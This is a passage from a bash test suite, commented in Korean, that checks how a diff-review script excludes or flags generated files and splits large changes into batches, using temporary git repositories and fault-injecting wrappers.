    "src/a.py: linguist-generated: set" "전역 설정이 src/a.py 에 표시를 단다(양성 대조)"
  echo 'x = 2' > "$R/src/a.py"; echo 'n = 1' > "$R/n.py"
  OUT=$(cd "$R" && GIT_CONFIG_GLOBAL="$ROOT/gitconfig-attr" bash "$RDIFF" --dir "$D" --iter 1 --mode session 2>"$ROOT/err"); RC=$?
  assert_eq "$RC" 0 "rc 0"
  assert_line "$D/review-i1.diff" "+++ b/src/a.py" "리뷰 diff 에 src/a.py 가 있다"
  assert_file_absent "$D/review-i1.gen-files" "^[a-z]+${TAB}src/a\\.py${TAB}" "gen-files 에 src/a.py 줄이 없다"
}

# 생성 파일로 뺄 경로가 다른 바뀐 경로의 폴더 이름이면 빼지 않고 리뷰한다. 그 다른 경로가 문서 경로로 빠지는
# 것이어도 같다(폴더 이름은 문서 경로를 빼기 전의 바뀐 경로 전부로 본다).
case_gen_dirname_restored() {
  echo "[생성 파일 — 폴더 이름이기도 한 yarn.lock 은 리뷰한다]"
  local inner
  for inner in a.py README.md; do
    mkgen
    rm "$R/yarn.lock"; mkdir "$R/yarn.lock"; echo 'y = 1' > "$R/yarn.lock/$inner"
    [ "$inner" = README.md ] && echo 'x = 2' > "$R/src/a.py"
    rd --mode session
    assert_eq "$RC" 0 "$inner: rc 0"
    assert_line "$D/review-i1.diff" "--- a/yarn.lock" "$inner: 리뷰 diff 에 지운 yarn.lock 이 있다"
    [ "$inner" = a.py ] && assert_line "$D/review-i1.diff" "+++ b/yarn.lock/a.py" "$inner: 리뷰 diff 에 yarn.lock/a.py 가 있다"
    assert_eq "$(grep -F '생성 파일로 빼지 않고 리뷰한다' "$ROOT/err" | grep -cF 'yarn.lock')" 1 "$inner: stderr 에 yarn.lock 을 리뷰한다는 줄"
    assert_file_absent "$D/review-i1.gen-files" "^[a-z]+${TAB}yarn\\.lock${TAB}" "$inner: gen-files 에 yarn.lock 줄이 없다"
  done
}

# 공백 · 한글 · 줄바꿈 · 탭이 든 이름이 판정 파일의 줄을 위조하지 못한다(Review Focus 1).
case_gen_odd_names() {
  echo "[생성 파일 — 이상한 이름]"
  mkgen
  echo 'a' > "$A/sp ace.lock"; echo 'b' > "$A/한글.lock"; echo 'k' > "$A/k ey.lock"
  echo '"k ey.lock" -linguist-generated' >> "$A/.gitattributes"
  gen_base odd
  echo 'a2' > "$R/sp ace.lock"; echo 'b2' > "$R/한글.lock"; echo 'k2' > "$R/k ey.lock"
  echo 'f' > "$R/a
exclude${TAB}x${TAB}name${TAB}1${TAB}1.lock"
  rd --mode session
  assert_eq "$RC" 0 "rc 0"
  assert_file_absent "$D/review-i1.diff" '^\+\+\+ b/sp ace\.lock' "리뷰 diff 에 sp ace.lock 이 없다"
  assert_file_absent "$D/review-i1.diff" '^\+\+\+ b/한글\.lock' "리뷰 diff 에 한글.lock 이 없다"
  assert_eq "$(grep -c "^exclude${TAB}" "$D/review-i1.gen-files")" 2 "exclude 줄 둘(위조한 줄 없음)"
  assert_eq "$(gen_row exclude 'sp\ ace.lock')" "exclude${TAB}sp\\ ace.lock${TAB}name${TAB}1${TAB}1" "공백 든 경로는 이스케이프해 적는다"
  assert_eq "$(grep -c "^flag${TAB}" "$D/review-i1.gen-files")" 1 "flag 줄 하나"
  assert_eq "$(gen_row kept 'k\ ey.lock')" "kept${TAB}k\\ ey.lock${TAB}repo-attr" "kept 줄의 공백 든 경로도 이스케이프해 적는다"
  assert_eq "$(wc -l < "$D/review-i1.gen-files" | tr -d ' ')" 10 "gen-files 는 수 여섯 줄 + 판정 네 줄"
  assert_eq "$(awk -F '\t' 'NR > 6 && !(($1 == "exclude" && NF == 5) || (($1 == "flag" || $1 == "kept") && NF == 3)) { n++ } END { print n + 0 }' "$D/review-i1.gen-files")" \
    0 "줄마다 탭 수가 정해진 수다"
  assert_eq "$(field generated_excluded "$OUT") $(field generated_flagged "$OUT") $(field generated_kept "$OUT")" "2 1 1" \
    "generated_excluded 2 · generated_flagged 1 · generated_kept 1"
}

# topic 모드는 범위 파일의 tree: 가 트리 해시다 — 변경 쪽 속성을 그 트리에서 읽는다(Review Focus 3).
case_gen_topic_tree_head() {
  echo "[생성 파일 — topic 모드의 트리 해시]"
  mkgen
  echo 'src/a.py linguist-generated' >> "$R/.gitattributes"
  echo 'x = 2' > "$R/src/a.py"
  g "$R" commit -q -am topic
  printf 'status: ok\nboundary: %s\ntree: %s\n' "$C0" "$(git -C "$R" rev-parse 'HEAD^{tree}')" > "$D/topic-scope.txt"
  rd --mode topic --scope-file "$D/topic-scope.txt"
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(gen_row flag src/a.py)" "flag${TAB}src/a.py${TAB}change-attr" "flag 줄(change-attr)"
}

# paths 모드 — 판정은 glob 에 맞는 경로로만 한다(Review Focus 4).
case_gen_paths_mode_only_generated() {
  echo "[생성 파일 — paths 모드에서 생성 파일뿐]"
  mkgen
  echo 'dep@2' > "$R/yarn.lock"; echo 'x = 2' > "$R/src/a.py"
  rd --mode paths --globs yarn.lock
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(gen_row kept yarn.lock)" "kept${TAB}yarn.lock${TAB}only-generated" "kept 줄(only-generated)"
  assert_eq "$(field filtered_files "$OUT")" 1 "filtered_files: 1"
}

# 뺄 경로가 묶음 상한보다 많아도 전부 빠지고 조각이 전부 gen.diff 에 있다(Review Focus 5).
case_gen_many_excluded() {
  echo "[생성 파일 — 뺄 경로 520개]"
  mkgen
  local i
  for i in $(seq 1 520); do echo "<p>$i</p>" > "$A/out/f$i.gen.html"; done
  gen_base many
  for i in $(seq 1 520); do echo "<p>$i-2</p>" > "$R/out/f$i.gen.html"; done
  echo 'x = 2' > "$R/src/a.py"
  rd --mode session
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(field generated_excluded "$OUT")" 520 "generated_excluded: 520"
  assert_eq "$(grep -c '^diff --git ' "$D/review-i1.gen.diff" 2>/dev/null)" 520 "gen.diff 의 diff 머리 520"
  assert_eq "$(grep -c '^+++ b/out/f' "$D/review-i1.diff")" 0 "리뷰 diff 에 out/f*.gen.html 이 없다"
  assert_eq "$(field filtered_files "$OUT")" 1 "filtered_files: 1"
}

# 속성 읽기 · 판정이 실패하면 빼지 않고 넘어가지 않는다 — rc 4, 결과 파일을 내지 않는다(AC16).
# gen_files.py 는 decide · join 을 따로 실패시킨다 — 둘 다 실패시키면 decide 의 실패가 뒤 걸음에서도 드러나
# join 의 rc 를 보지 않아도 통과한다(join 만 실패하면 판정 줄이 비어 조용히 빠진다).
case_gen_failure_stops() {
  echo "[생성 파일 — 실패하면 멈춘다]"
  local v shim real
  for v in local-unreadable check-attr decide join; do
    mkgen
    echo 'dep@2' > "$R/yarn.lock"; echo 'x = 2' > "$R/src/a.py"
    : > "$D/review-i1.diff"; : > "$D/review-i1.gen-files"; : > "$D/review-i1.gen.diff"
    shim="$ROOT/shim-$v"; mkdir -p "$shim"
    case "$v" in
      local-unreadable)
        echo 'x text' > "$R/.git/info/attributes"; chmod 000 "$R/.git/info/attributes"
        rd --mode session
        chmod 644 "$R/.git/info/attributes" ;;
      check-attr)
        real="$(command -v git)"
        { printf '#!/bin/bash\nreal=%q\n' "$real"
          printf '%s\n' 'for a in "$@"; do [ "$a" = check-attr ] && exit 128; done' 'exec "$real" "$@"'; } > "$shim/git"
        chmod +x "$shim/git"
        OUT=$(cd "$R" && PATH="$shim:$PATH" bash "$RDIFF" --dir "$D" --iter 1 --mode session 2>"$ROOT/err"); RC=$? ;;
      decide|join)
        real="$(command -v python3)"
        { printf '#!/bin/bash\nreal=%q\nsub=%q\n' "$real" "$v"
          printf '%s\n' 'g=0' 'for a in "$@"; do case "$a" in */gen_files.py) g=1 ;; "$sub") [ "$g" -eq 1 ] && exit 1 ;; esac; done' \
            'exec "$real" "$@"'; } > "$shim/python3"
        chmod +x "$shim/python3"
        OUT=$(cd "$R" && PATH="$shim:$PATH" bash "$RDIFF" --dir "$D" --iter 1 --mode session 2>"$ROOT/err"); RC=$? ;;
    esac
    assert_eq "$RC" 4 "$v: rc 4"
    [ ! -e "$D/review-i1.diff" ] && ok "$v: review-i1.diff 가 없다" || no "$v: review-i1.diff 가 남았다"
    [ ! -e "$D/review-i1.gen-files" ] && [ ! -e "$D/review-i1.gen.diff" ] \
      && ok "$v: 새 파일 둘이 없다" || no "$v: gen-files · gen.diff 가 남았다"
  done
}

# ── 뺄 근거를 읽는 커밋 · 모드가 바뀐 파일 ─────────────────────────────────────
# range 의 시작이 리뷰하는 브랜치 안의 커밋이면(좁은 재리뷰 · 쌓인 PR) 뺄 근거를 시작이 아니라
# merge-base(시작, origin/HEAD) 에서 읽는다 — 브랜치가 스스로 단 속성 · 스스로 더한 이름 · 스스로 바꾼 모드로는
# 빠지지 않는다(AC22). 리뷰 diff 의 범위(시작..끝)는 그대로다.
case_gen_range_branch_start_reads_merge_base() {
  echo "[생성 파일 — range 의 시작이 브랜치 안 커밋이면 머지 기준에서 근거를 읽는다]"
  mkgen
  mkdir -p "$R/app"
  echo 'def login(): pass' > "$R/app/auth.py"
  echo 'app/** linguist-generated' >> "$R/.gitattributes"
  echo 'n@1' > "$R/new.lock"
  chmod +x "$R/web/app.min.js"
  g "$R" add -A; g "$R" commit -q -m first
  local first; first=$(git -C "$R" rev-parse HEAD)
  echo 'def login(): return 1' > "$R/app/auth.py"
  echo 'n@2' > "$R/new.lock"
  echo 'var a=2;' > "$R/web/app.min.js"
  echo 'dep@2' >> "$R/yarn.lock"
  echo '<p>2</p>' > "$R/out/a.gen.html"
  echo 'x = 2' > "$R/src/a.py"
  g "$R" commit -q -am second
  local second; second=$(git -C "$R" rev-parse HEAD)
  # 양성 대조 — 시작 커밋의 속성 파일은 app/auth.py 에 표시를 단다(옛 동작이면 base-attr 로 빠졌다).
  assert_eq "$(git -C "$R" check-attr --source "$first" linguist-generated -- app/auth.py)" \
    "app/auth.py: linguist-generated: set" "시작 커밋의 속성 파일은 app/auth.py 에 표시를 단다(양성 대조)"
  printf 'start: %s\nend: %s\n' "$first" "$second" > "$D/range-scope.txt"
  rd --mode range --scope-file "$D/range-scope.txt"
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(field base "$OUT")" "$first" "base 는 시작 커밋 그대로"
  assert_eq "$(sort "$D/review-i1.names")" "$(git -C "$R" diff --name-only "$first" "$second" | sort)" \
    "names 는 시작..끝 의 바뀐 경로 그대로"
  assert_line "$D/review-i1.diff" "+++ b/app/auth.py" "리뷰 diff 에 app/auth.py 가 있다"
  assert_eq "$(gen_row flag app/auth.py)" "flag${TAB}app/auth.py${TAB}change-attr" "app/auth.py 는 표시만(change-attr)"
  assert_line "$D/review-i1.diff" "+++ b/new.lock" "리뷰 diff 에 브랜치가 더한 new.lock 이 있다"
  assert_eq "$(gen_row flag new.lock)" "flag${TAB}new.lock${TAB}new-file" "new.lock 은 표시만(new-file)"
  assert_line "$D/review-i1.diff" "+++ b/web/app.min.js" "리뷰 diff 에 브랜치가 모드를 바꾼 web/app.min.js 가 있다"
  assert_eq "$(gen_row flag web/app.min.js)" "flag${TAB}web/app.min.js${TAB}mode-change" "web/app.min.js 는 표시만(mode-change)"
  # 양의 짝 — 머지 기준에 근거가 있는 경로는 여전히 빠진다.
  assert_no_line "$D/review-i1.diff" "+++ b/yarn.lock" "머지 기준에 있던 yarn.lock 은 빠진다"
  assert_eq "$(gen_row exclude yarn.lock | cut -f 3)" name "yarn.lock 은 name"
  assert_no_line "$D/review-i1.diff" "+++ b/out/a.gen.html" "머지 기준의 속성 파일이 단 out/a.gen.html 은 빠진다"
  assert_eq "$(gen_row exclude out/a.gen.html | cut -f 3)" base-attr "out/a.gen.html 은 base-attr"
  assert_eq "$(field generated_excluded "$OUT") $(field generated_flagged "$OUT")" "2 3" "generated_excluded 2 · generated_flagged 3"
}

# range 의 시작이 기본 브랜치의 조상이면 근거는 지금처럼 시작 커밋에서 읽는다 — 시작 뒤에 기본 브랜치에 머지된
# 속성 줄은 듣지 않는다(AC22).
case_gen_range_trunk_start_reads_start() {
  echo "[생성 파일 — range 의 시작이 기본 브랜치의 조상이면 시작에서 근거를 읽는다]"
  mkgen
  echo 'dep@2' >> "$R/yarn.lock"; echo 'x = 2' > "$R/src/a.py"
  g "$R" commit -q -am work
  echo 'src/a.py linguist-generated' >> "$A/.gitattributes"; g "$A" commit -q -am later
  git -C "$R" fetch -q origin
  assert_eq "$(git -C "$R" check-attr --source refs/remotes/origin/HEAD linguist-generated -- src/a.py)" \
    "src/a.py: linguist-generated: set" "기본 브랜치의 지금 끝은 src/a.py 에 표시를 단다(양성 대조)"
  printf 'start: %s\nend: %s\n' "$C0" "$(git -C "$R" rev-parse HEAD)" > "$D/range-scope.txt"
  rd --mode range --scope-file "$D/range-scope.txt"
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(gen_row exclude yarn.lock)" "exclude${TAB}yarn.lock${TAB}name${TAB}1${TAB}0" "yarn.lock 은 name 으로 빠진다"
  assert_no_line "$D/review-i1.diff" "+++ b/yarn.lock" "리뷰 diff 에 yarn.lock 이 없다"
  assert_line "$D/review-i1.diff" "+++ b/src/a.py" "리뷰 diff 에 src/a.py 가 있다"
  assert_file_absent "$D/review-i1.gen-files" "^[a-z]+${TAB}src/a\\.py${TAB}" "gen-files 에 src/a.py 줄이 없다"
  assert_eq "$(field generated_excluded "$OUT") $(field generated_flagged "$OUT")" "1 0" "generated_excluded 1 · generated_flagged 0"
}

# range 인데 origin/HEAD 가 없으면 시작이 머지된 커밋인지 알 수 없다 — 빼지 않고 표시만 단다(AC21).
case_gen_range_no_origin_head_flags_only() {
  echo "[생성 파일 — range 에서 origin/HEAD 가 없으면 빼지 않고 표시만]"
  mkgen
  echo 'dep@2' >> "$R/yarn.lock"; echo '<p>2</p>' > "$R/out/a.gen.html"; echo 'k@2' > "$R/keep.lock"
  echo 'var b;' > "$R/x.min.js"; echo 'x = 2' > "$R/src/a.py"
  g "$R" add -A; g "$R" commit -q -m work
  printf 'start: %s\nend: %s\n' "$C0" "$(git -C "$R" rev-parse HEAD)" > "$D/range-scope.txt"
  git -C "$R" remote set-head origin -d
  rd --mode range --scope-file "$D/range-scope.txt"
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(field degraded "$OUT")" no "degraded: no"
  assert_line "$D/review-i1.diff" "+++ b/yarn.lock" "리뷰 diff 에 yarn.lock 이 있다"
  assert_line "$D/review-i1.diff" "+++ b/out/a.gen.html" "리뷰 diff 에 out/a.gen.html 이 있다"
  assert_eq "$(gen_row flag yarn.lock)" "flag${TAB}yarn.lock${TAB}no-origin-head" "yarn.lock 은 표시만(no-origin-head)"
  assert_eq "$(gen_row flag out/a.gen.html)" "flag${TAB}out/a.gen.html${TAB}no-origin-head" "out/a.gen.html 은 표시만(no-origin-head)"
  assert_eq "$(gen_row flag x.min.js)" "flag${TAB}x.min.js${TAB}new-file" "새 x.min.js 는 new-file 그대로"
  assert_eq "$(gen_row kept keep.lock)" "kept${TAB}keep.lock${TAB}repo-attr" "뗀 keep.lock 은 repo-attr 그대로"
  assert_eq "$(field generated_excluded "$OUT") $(field generated_flagged "$OUT")" "0 3" "generated_excluded 0 · generated_flagged 3"
  [ -f "$D/review-i1.gen.diff" ] && [ ! -s "$D/review-i1.gen.diff" ] \
    && ok "gen.diff 는 있고 비었다" || no "gen.diff 가 없거나 비지 않았다"
  # 양의 짝 — origin/HEAD 를 되살리면 같은 범위에서 빠진다.
  git -C "$R" remote set-head origin --auto >/dev/null
  rd --mode range --scope-file "$D/range-scope.txt"
  assert_eq "$RC" 0 "set-head 뒤 rc 0"
  assert_eq "$(gen_row exclude yarn.lock | cut -f 3)" name "set-head 뒤 yarn.lock 은 name 으로 빠진다"
  assert_eq "$(gen_row exclude out/a.gen.html | cut -f 3)" base-attr "set-head 뒤 out/a.gen.html 은 base-attr 로 빠진다"
}

# 기준에 있던 파일의 종류 · 모드가 바뀌면 이름 규칙 · 기준 속성에 맞아도 빼지 않고 표시만 단다(AC20).
case_gen_mode_change_flagged() {
  echo "[생성 파일 — 종류 · 모드가 바뀐 파일은 빼지 않고 표시만]"
  local mode
  for mode in session branch; do
    mkgen
    rm "$R/yarn.lock"; ln -s src/a.py "$R/yarn.lock"
    chmod +x "$R/web/app.min.js" "$R/out/a.gen.html"
    printf 'b\000u\000n2\n' > "$R/bun.lockb"
    echo 'x = 2' > "$R/src/a.py"
    if [ "$mode" = branch ]; then g "$R" add -A; g "$R" commit -q -m modes; fi
    rd --mode "$mode"
    assert_eq "$RC" 0 "$mode: rc 0"
    assert_eq "$(gen_row flag yarn.lock)" "flag${TAB}yarn.lock${TAB}mode-change" "$mode: 링크로 바뀐 yarn.lock 은 표시만(mode-change)"
    assert_line "$D/review-i1.diff" "+++ b/yarn.lock" "$mode: 리뷰 diff 에 yarn.lock 이 있다"
    assert_line "$D/review-i1.diff" "new file mode 120000" "$mode: 리뷰 diff 에 링크가 된 것이 보인다"
    assert_eq "$(gen_row flag web/app.min.js)" "flag${TAB}web/app.min.js${TAB}mode-change" "$mode: 실행 비트가 붙은 web/app.min.js 는 표시만(mode-change)"
    assert_line "$D/review-i1.diff" "diff --git a/web/app.min.js b/web/app.min.js" "$mode: 리뷰 diff 에 web/app.min.js 가 있다"
    assert_eq "$(gen_row flag out/a.gen.html)" "flag${TAB}out/a.gen.html${TAB}mode-change" "$mode: 기준 속성이 단 경로도 모드가 바뀌면 표시만(mode-change)"
    # 양의 짝 — 모드가 그대로인 생성 파일은 같은 실행에서 빠진다.
    assert_eq "$(gen_row exclude bun.lockb | cut -f 3)" name "$mode: 모드가 그대로인 bun.lockb 는 name 으로 빠진다"
    assert_eq "$(field generated_excluded "$OUT") $(field generated_flagged "$OUT")" "1 3" "$mode: generated_excluded 1 · generated_flagged 3"
  done
}

# 기준선을 풀지 못한 갈래 — 새 세 줄은 - 이고 새 파일 둘은 있고 비었다.
case_gen_degraded_baseline() {
  echo "[생성 파일 — 기준선을 풀지 못하면]"
  mkfix
  g "$R" checkout -q --detach
  echo 'x = 2' > "$R/src/a.py"
  rd --mode session
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(field generated_excluded "$OUT") $(field generated_flagged "$OUT") $(field generated_kept "$OUT")" "- - -" "generated_* 셋이 -"
  [ -f "$D/review-i1.gen-files" ] && [ ! -s "$D/review-i1.gen-files" ] \
    && ok "gen-files 는 있고 비었다" || no "gen-files 가 없거나 비지 않았다"
  [ -f "$D/review-i1.gen.diff" ] && [ ! -s "$D/review-i1.gen.diff" ] \
    && ok "gen.diff 는 있고 비었다" || no "gen.diff 가 없거나 비지 않았다"
}

# ── 크기와 묶음 ───────────────────────────────────────────────────────────
# 크기 숫자는 review_batches.py 에만 있다 — 큰 파일은 70000 바이트(줄마다 + 가 붙어 조각은 더 크다), 너무 큰 파일은
# 1100000 바이트로 줄을 채워 만든다.

chunk_bytes() {   # chunk_bytes <diff> <diff --git 머리 줄> — 그 머리부터 다음 머리 앞까지의 바이트 수
  H="$2" awk 'BEGIN { RS = "\n"; ORS = "\n" } /^diff --git / { on = ($0 == ENVIRON["H"]) } on { print }' "$1" | wc -c | tr -d ' '
}

# 아무 규칙에도 걸리지 않고 묶음이 하나인 변경 — 있는 열한 줄 값과 리뷰 diff 가 그대로다(AC9).
case_size_single_batch_unchanged() {
  echo "[크기 — 묶음 하나인 변경은 그대로]"
  local mode files head k six
  for mode in session branch; do
    mkfix
    echo 'x = 2' > "$R/src/a.py"
    if [ "$mode" = branch ]; then
      g "$R" commit -q -am one; files=1; head="$(git -C "$R" rev-parse HEAD)"
    else
      echo 'n = 1' > "$R/new.py"; files=2; head=worktree
    fi
    rd --mode "$mode"
    assert_eq "$RC" 0 "$mode: rc 0"
    assert_eq "$(head -n 11 <<< "$OUT")" "mode: $mode
base: $C0
head: $head
degraded: no
degraded_reason: -
files: $files
filtered_files: $files
excluded: 0
kept_model: 0
doc_paths_source: default
self_state: 0" "$mode: 있는 열한 줄이 기대값과 같다"
    six=""
    for k in generated_excluded generated_flagged generated_kept large_files too_large batches; do six="$six$(field "$k" "$OUT") "; done
    assert_eq "$six" "0 0 0 0 0 1 " "$mode: 새 여섯 줄이 0 0 0 0 0 1"
    cmp -s "$D/review-i1.diff" "$D/review-i1.full.diff" && ok "$mode: review-i1.diff 와 full.diff 가 같다" \
      || no "$mode: review-i1.diff 와 full.diff 가 다르다"
    assert_eq "$(wc -l 2>/dev/null < "$D/review-i1.batches" | tr -d ' ')" "$files" "$mode: review-i1.batches 의 줄 수 = filtered_files"
  done
}

mk_large_alone() {   # src/a.py 고침 + 새 big.html(70000 바이트)
  mkfix
  echo 'x = 2' > "$R/src/a.py"
  yes 'x = 1' | head -c 70000 > "$R/big.html"
}

# 큰 파일은 혼자 한 묶음이고 기준 브랜치 속성 파일 안내가 나온다 — 리뷰는 하므로 degraded 가 아니다(AC8 · AC14).
case_size_large_alone() {
  echo "[크기 — 큰 파일은 혼자 한 묶음]"
  mk_large_alone
  rd --mode session
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(field large_files "$OUT")" 1 "large_files: 1"
  assert_eq "$(field batches "$OUT")" 2 "batches: 2"
  assert_eq "$(field degraded "$OUT")" no "degraded: no"
  assert_eq "$(gen_row large big.html)" "large${TAB}big.html${TAB}$(chunk_bytes "$D/review-i1.diff" 'diff --git a/big.html b/big.html')" \
    "large 줄(경로 · 리뷰 diff 의 조각 바이트)"
  assert_eq "$(grep -F 'big.html' "$ROOT/err" | grep -cF 'linguist-generated')" 1 "stderr 에 big.html 과 linguist-generated 가 든 줄 하나"
  assert_line "$D/review-i1.diff" "+++ b/big.html" "리뷰 diff 에 big.html 이 있다"
}

# 표시 파일도 크기 규칙만 따른다 — 작은 표시 파일은 묶음을 늘리지 않는다(AC8 셋째).
case_size_flag_small_no_extra_batch() {
  echo "[크기 — 작은 표시 파일은 묶음을 늘리지 않는다]"
  mkgen
  echo 'var b;' > "$R/x.min.js"
  echo 'x = 2' > "$R/src/a.py"
  rd --mode session
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(field generated_flagged "$OUT")" 1 "generated_flagged: 1"
  assert_eq "$(field batches "$OUT")" 1 "batches: 1"
}

# 너무 큰 파일은 본문을 싣지 않고 리뷰하지 않았다고 알린다 — filtered_files 에는 센다(AC13 · AC14).
case_size_too_large() {
  echo "[크기 — 너무 큰 파일은 본문을 싣지 않는다]"
  local mode
  for mode in session branch; do
    mkfix
    echo 'x = 2' > "$R/src/a.py"
    yes 'x = 1' | head -c 1100000 > "$R/huge.json"
    if [ "$mode" = branch ]; then g "$R" add -A; g "$R" commit -q -m huge; fi
    rd --mode "$mode"
    assert_eq "$RC" 0 "$mode: rc 0"
    assert_eq "$(field too_large "$OUT")" 1 "$mode: too_large: 1"
    assert_eq "$(field degraded "$OUT")" yes "$mode: degraded: yes"
    assert_eq "$(field files "$OUT")" 2 "$mode: files 는 수(2)"
    assert_eq "$(field filtered_files "$OUT")" 2 "$mode: filtered_files: 2"
    assert_eq "$(H='diff --git a/huge.json b/huge.json' awk '/^diff --git / { on = ($0 == ENVIRON["H"]) } on && /^qg: 본문을 싣지 않았다/ { n++ } END { print n + 0 }' "$D/review-i1.diff")" \
      1 "$mode: huge.json 조각에 「qg: 본문을 싣지 않았다」 한 줄"
    local cl; cl="$(H='diff --git a/huge.json b/huge.json' awk '/^diff --git / { on = ($0 == ENVIRON["H"]) } on { n++ } END { print n + 0 }' "$D/review-i1.diff")"
    [ "$cl" -ge 2 ] && [ "$cl" -le 6 ] && ok "$mode: huge.json 조각은 머리 줄과 알림뿐($cl 줄)" \
      || no "$mode: huge.json 조각의 줄 수가 $cl 이다"
    assert_line "$D/review-i1.diff" "+++ b/src/a.py" "$mode: 리뷰 diff 에 src/a.py 는 그대로 있다"
    assert_eq "$(grep -F 'huge.json' "$ROOT/err" | grep -cF '리뷰하지 않았다')" 1 "$mode: stderr 에 huge.json 과 「리뷰하지 않았다」 가 든 줄"
    assert_eq "$(grep -F 'huge.json' "$ROOT/err" | grep -cF 'linguist-generated')" 1 "$mode: stderr 에 huge.json 과 linguist-generated 가 든 줄"
    assert_eq "$(gen_row too-large huge.json | cut -f 1-2)" "too-large${TAB}huge.json" "$mode: too-large 줄"
    case "$(gen_row too-large huge.json | cut -f 3)" in
      ''|*[!0-9]*) no "$mode: too-large 줄의 바이트가 수가 아니다" ;;
      *) [ "$(gen_row too-large huge.json | cut -f 3)" -ge 1100000 ] && ok "$mode: too-large 줄의 바이트는 줄이기 전 크기" \
           || no "$mode: too-large 줄의 바이트가 줄이기 전 크기보다 작다" ;;
    esac
  done
}

# 문서 경로를 뺀 바뀐 파일이 너무 큰 파일뿐이어도 filtered_files 는 0 이 아니다(AC13 뒤).
case_size_too_large_only() {
  echo "[크기 — 너무 큰 파일뿐인 변경]"
  mkfix
  yes 'x = 1' | head -c 1100000 > "$R/huge.json"
  rd --mode session
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(field filtered_files "$OUT")" 1 "filtered_files: 1(0 이 아니다)"
  assert_eq "$(field degraded "$OUT")" yes "degraded: yes"
}

# 속성 파일이 되돌려 남긴 큰 파일에는 속성 파일 안내를 내지 않는다(AC14).
case_size_kept_no_hint() {
  echo "[크기 — 남긴 큰 파일에는 속성 파일 안내가 없다]"
  mkgen
  yes 'k@1' | head -c 70000 > "$R/keep.lock"
  echo 'x = 2' > "$R/src/a.py"
  rd --mode session
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(field large_files "$OUT")" 1 "large_files: 1"
  assert_eq "$(gen_row kept keep.lock)" "kept${TAB}keep.lock${TAB}repo-attr" "keep.lock 은 kept · repo-attr(양성 짝)"
  assert_eq "$(gen_row large keep.lock | cut -f 1-2)" "large${TAB}keep.lock" "keep.lock 의 large 줄(양성 짝)"
  assert_eq "$(grep -F 'keep.lock' "$ROOT/err" | grep -cF 'linguist-generated')" 0 "stderr 에 keep.lock 과 linguist-generated 가 함께 든 줄이 없다"
}

# 생성 파일뿐이라 남긴 너무 큰 파일 — 속성 파일 안내 대신 변경을 나누라고 알린다(AC14 · 결정 기록 B10).
case_size_only_generated_too_large() {
  echo "[크기 — 생성 파일뿐이라 남긴 너무 큰 파일]"
  mkgen
  yes 'dep@1' | head -c 1100000 > "$R/yarn.lock"
  rd --mode session
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(gen_row kept yarn.lock)" "kept${TAB}yarn.lock${TAB}only-generated" "kept 줄(only-generated)"
  assert_eq "$(field too_large "$OUT")" 1 "too_large: 1"
  assert_eq "$(grep -F 'yarn.lock' "$ROOT/err" | grep -cF '나눠야 인증된다')" 1 "stderr 에 yarn.lock 과 「나눠야 인증된다」 가 든 줄"
  assert_eq "$(grep -F 'yarn.lock' "$ROOT/err" | grep -cF 'linguist-generated')" 0 "stderr 에 yarn.lock 과 linguist-generated 가 함께 든 줄이 없다"
}

# 공백 · 탭 · 줄바꿈이 든 큰 파일 · 너무 큰 파일 이름 — stderr 줄과 gen-files 의 large · too-large 줄은 esc_name 꼴로
# 적는다. 날 이름이면 줄바꿈이 줄을 쪼개 판정 파일의 줄을 위조할 수 있다(Review Focus 1).
case_size_odd_names() {
  echo "[크기 — 이상한 이름의 큰 파일 · 너무 큰 파일]"
  local tl b
  mkfix
  echo 'x = 2' > "$R/src/a.py"
  yes 'x = 1' | head -c 70000 > "$R/big file.html"
  yes 'x = 1' | head -c 1100000 > "$R/hu${TAB}ge
x.json"
  rd --mode session
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(field large_files "$OUT") $(field too_large "$OUT")" "1 1" "large_files 1 · too_large 1"
  assert_eq "$(gen_row large 'big\ file.html' | cut -f 1-2)" "large${TAB}big\\ file.html" "large 줄의 공백 든 경로는 이스케이프해 적는다"
  tl="$(gen_row too-large "\$'hu\\tge\\nx.json'")"
  assert_eq "$(printf '%s' "$tl" | cut -f 1-2)" "too-large${TAB}\$'hu\\tge\\nx.json'" "too-large 줄의 탭 · 줄바꿈 든 경로는 이스케이프해 적는다"
  b="$(printf '%s' "$tl" | cut -f 3)"
  case "$b" in ''|*[!0-9]*) no "too-large 줄의 셋째 칸이 바이트 수가 아니다(${b})" ;; *) ok "too-large 줄의 셋째 칸은 바이트 수" ;; esac
  assert_eq "$(awk -F '\t' 'NR > 6 && !(($1 == "large" || $1 == "too-large") && NF == 3) { n++ } END { print n + 0 }' "$D/review-i1.gen-files")" \
    0 "gen-files 의 판정 줄마다 탭 수가 정해진 수다(위조한 줄 없음)"
  assert_eq "$(grep -F 'big\ file.html' "$ROOT/err" | grep -cF 'linguist-generated')" 1 "stderr 의 큰 파일 안내에 이스케이프한 경로"
  assert_eq "$(grep -F "\$'hu\\tge\\nx.json'" "$ROOT/err" | grep -cF '리뷰하지 않았다')" 1 "stderr 의 「리뷰하지 않았다」 줄에 이스케이프한 경로"
}

# 묶음 계획이 실패하면 멈춘다 — rc 4, 리뷰 diff 를 내지 않는다(AC16). 감싸개는 계획을 다 쓴 뒤 1 로 끝난다 — 쓰지 않고
# 끝나면 계획 파일이 없어 뒤 걸음(결과 파일 옮기기)이 대신 멈춰 rc 를 보지 않아도 통과한다.
case_size_planner_failure_stops() {
  echo "[크기 — 묶음 계획이 실패하면 멈춘다]"
  local shim real
  mkfix
  echo 'x = 2' > "$R/src/a.py"
  : > "$D/review-i1.diff"; : > "$D/review-i1.batches"
  shim="$ROOT/shim-batches"; mkdir -p "$shim"
  real="$(command -v python3)"
  { printf '#!/bin/bash\nreal=%q\n' "$real"
    printf '%s\n' 'for a in "$@"; do case "$a" in */review_batches.py) "$real" "$@"; exit 1 ;; esac; done' 'exec "$real" "$@"'; } > "$shim/python3"
  chmod +x "$shim/python3"
